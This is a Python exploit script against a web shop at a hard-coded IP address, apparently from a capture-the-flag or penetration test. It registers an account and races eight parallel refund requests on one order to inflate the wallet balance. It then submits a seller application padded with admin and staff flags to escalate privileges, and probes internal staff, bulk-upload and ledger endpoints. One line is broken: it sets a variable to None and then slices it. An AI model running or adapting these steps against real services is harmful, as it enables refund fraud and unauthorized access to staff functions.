import json, re, time, urllib.request, urllib.error, urllib.parse, http.cookiejar, concurrent.futures as cf
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
def sess():
    cj=http.cookiejar.CookieJar(); return cj, urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
tag=str(int(time.time()))
email=f"relog{tag}@example.test"; pw="Test1234!"
cj,op=sess()
op.open(urllib.request.Request(B+"/signup", data=urllib.parse.urlencode({"email":email,"password":pw}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=30).read()
html=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=30).read().decode()
oid=re.search(r'data-order="([0-9a-f]+)"', html).group(1)
lsid={c.name:c.value for c in cj}['lsid']
def refund(i):
    r=urllib.request.Request(B+"/api/refund", data=json.dumps({"orderId":oid}).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=30) as resp: return resp.read().decode()
    except Exception as e: return str(e)
with cf.ThreadPoolExecutor(max_workers=8) as ex: res=list(ex.map(refund, range(8)))
print("race ok count", sum('"ok":true' in x for x in res), flush=True)
acc=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=30).read().decode()
print("wallet", re.search(r'id="wallet">\$(\d+)', acc).group(1), flush=True)
# apply with nested caps + scope fields
payload={"store":"RelogStore","profile":{"description":"x","caps":["staff","seller"],"scope":"staff","scopes":["staff","seller"],"role":"staff","permissions":["staff","seller"],"is_staff":True,"staff":True,"admin":True,"isAdmin":True,"is_seller":True,"seller":True,"approved":True,"verified":True,"activated_seller":True,"tier":"staff","status":"approved"}}
r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
print("apply:", urllib.request.urlopen(r, timeout=30).read().decode()[:150], flush=True)
# re-signin fresh session
cj2,op2=sess()
op2.open(urllib.request.Request(B+"/signup".replace("signup","signin"), data=urllib.parse.urlencode({"email":email,"password":pw}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=30).read()
lsid2={c.name:c.value for c in cj2}.get('lsid','')
print("new lsid differs:", lsid2!=lsid, flush=True)
def get2(path):
    try:
        with op2.open(urllib.request.Request(B+path, headers={"User-Agent":UA}), timeout=30) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
c,ib=get2('/internal'); print("internal:", c, "staff-open:", "Staff scope required" not in ib, ib[:100].replace('\n',' '), flush=True)
c,bb=op2.open(urllib.request.Request(B+"/api/seller/bulk", data=b'{"manifest":"{}","sig":"x"}', headers={"User-Agent":UA,"Content-Type":"application/json"}), timeout=30).read().decode(), None
print("bulk:", bb[:150], flush=True)
c,lb=get2('/api/internal/ledger'); print("ledger:", lb[:150], flush=True)
print("creds", email, pw, "order", oid)
